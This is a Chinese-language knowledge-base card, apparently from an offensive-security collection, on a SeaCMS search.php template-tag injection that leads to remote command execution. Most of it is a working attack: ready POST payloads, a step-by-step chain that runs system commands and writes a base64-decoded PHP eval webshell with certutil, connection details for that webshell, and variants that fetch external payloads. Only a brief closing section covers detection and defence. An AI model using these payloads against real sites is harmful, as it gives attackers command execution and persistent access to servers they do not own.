---
id: web-php-rce-seacms-search-order-template-tag-injection-command-exec
title: SeaCMS search.php order 参数模板标签注入：}{end if}{if:1) 闭合/重开标签注入 PHP，system($_POST[cmd]) 任意命令
type: scenario
domain: web
path: web/php/rce
technique: seacms-search-order-template-tag-injection-rce
tags:
- php
- seacms
- cms
- rce
- template-injection
- command-exec
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1062
  verified_at: '2026-12-11T04:40:31+08:00'
  notes: 已对照原文全文及14张图核对：searchtype=5&order=}{end if}{if:1)$_POST[func]($_POST[cmd]);if(1}{end if}载荷与原文curl一致，xray poc-yaml-seacmsv645命中、phpinfo验证（06图）、echo base64写1.txt+certutil -decode生成2.php两连与原文一致，base64解码为<?php @eval($_POST[attack]) ?>；与既有卡web-php-rce-seacms-search-template-code-execution同sink但注入参数(order vs searchword/searchpage+9[]数组)与载荷构造不同，并列保留（append_scenario）成立
url: /docs/web/php/rce/web-php-rce-seacms-search-order-template-tag-injection-command-exec/
draft: false
kb_aliases:
- SeaCMS 6.45 RCE
- 海洋CMS 命令执行
- searchtype=5 order 注入
- seacmsv645-command-exec
- '{if:} 标签注入'
- 模板标签注入命令执行
---

## 一句话结论

SeaCMS（原文以 xray POC `seacmsv645-command-exec` 检出）的 `search.php` 把 `order` 参数未经充分过滤地带入模板标签解析，攻击者提交 `order=}{end if}{if:1)$_POST[func]($_POST[cmd]);if(1}{end if}` 即可先用 `}{end if}` 闭合外层 `{if:}` 标签、再用新的 `{if:1)...if(1}` 标签把任意 PHP 语句（如 `system($_POST[cmd])`）注入编译后的模板并执行，实现无文件上传点的任意命令执行，随后用 `certutil -decode` 落地 webshell。

## 原理

- SeaCMS 的模板引擎把模板中的 `{if:条件}...{end if}` 标签编译成 PHP 代码后执行。`search.php` 处理搜索排序时把用户可控的 `order` 值拼进模板标签所在的表达式/模板片段，且没有对 `{`、`}`、`)` 等标签语法字符做转义或白名单。
- 攻击者用 `}` 提前闭合外层标签、用 `{end if}` 收尾，随后重新打开 `{if:1)` 标签：标签体内的内容会被当作模板标签的 PHP 分支体参与编译，于是 `$_POST[func]($_POST[cmd])` 变成可执行 PHP 语句。`func` 与 `cmd` 分离设计让同一次注入即可调用任意函数（`system`、`assert` 等）执行任意命令。
- 这条链把"SQL 排序参数"变成了模板源码注入点：参数虽名为 order，但实际流向是模板解析而非数据库排序值的严格校验，属于典型的模板注入（SSTI 于 CMS 自研模板引擎）。
- 写马阶段不依赖引号：先用 `echo <base64文本>>1.txt` 把 base64 内容写入文本文件，再用 Windows 自带 `certutil -decode 1.txt 2.php` 还原成 PHP 木马，规避特殊字符与简单 WAF 特征。

## 触发条件

- 目标为存在该 Nday 的 SeaCMS 版本（原文经 xray POC `seacmsv645-command-exec` 命中）。
- `/search.php` 可达且 `searchtype=5` 的搜索路径会用到 `order` 参数。
- 模板引擎对该参数启用了 `{if:}` 标签解析（默认模板机制即可）。

## 利用步骤

1. 探测：对 `http://target/search.php` 发送 POST body `searchtype=5&order=}{end if}{if:1)phpinfo();if(1}{end if}`，响应中出现 phpinfo 输出即确认模板标签注入可执行 PHP。
2. 命令执行：将标签体内的语句改为 `$_POST[func]($_POST[cmd]);`，同请求附带 `func=system&cmd=whoami` 等，获得命令回显。
3. 写马：`cmd=echo PD9waHAgQGV2YWwoJF9QT1NUWydhdHRhY2snXSkgPz4=>1.txt` 写入 base64 文本，再 `cmd=certutil -decode 1.txt 2.php` 生成 webshell（内容为 `<?php @eval($_POST['attack']) ?>`）。
4. 用菜刀/AntSword 连接 `http://target/2.php`（密码 `attack`），或直接把第四步命令替换为任意命令执行。

## PoC

```http
POST /search.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

searchtype=5&order=}{end if}{if:1)$_POST[func]($_POST[cmd]);if(1}{end if}&func=system&cmd=whoami
```

写马两连（同一注入体，换 `cmd`）：

```http
searchtype=5&order=}{end if}{if:1)$_POST[func]($_POST[cmd]);if(1}{end if}&func=system&cmd=echo PD9waHAgQGV2YWwoJF9QT1NUWydhdHRhY2snXSkgPz4=>1.txt
searchtype=5&order=}{end if}{if:1)$_POST[func]($_POST[cmd]);if(1}{end if}&func=system&cmd=certutil -decode 1.txt 2.php
```

## 变体与关联

- 同一注入原语可把 `func` 换成 `assert`/`eval` 等直接执行 PHP 代码，或以 `cmd=copy`/`bitsadmin`/`certutil -urlcache` 组合下载外部载荷。
- 关联：[[web-php-rce-zzzcms-admin-template-assert-webshell]]（同属 CMS 模板标签注入写 assert/payload）、[[web-generic-ssti-maccms-ifex-template-tag-eval-injection]]（另一 CMS 的模板标签注入）、[[web-generic-file-inclusion-seacms-admin-safe-arbitrary-file-download]]（同 CMS 其他漏洞点）。
- 通用模式：自研模板引擎的 `{if:}{end if}` 类标签如果对用户输入不做语法定界校验，任何拼接进标签的参数都可能成为 PHP 代码注入点。

## 检测与防御

- 升级 SeaCMS 至修复版本；对 `order`、`searchtype` 等参数做严格白名单（仅允许 `id`、`time`、`hits` 等固定字段和 `asc/desc`）。
- 模板渲染前对用户输入统一实体化转义 `{`、`}`、`:` 等标签字符；避免把请求参数拼进模板源码。
- WAF/日志侧检测 `}{end if}`、`{if:1)`、`$_POST[func]`、`phpinfo()` 等特征串；监控 Web 目录新增 `.php` 文件与 `certutil -decode` 子进程。
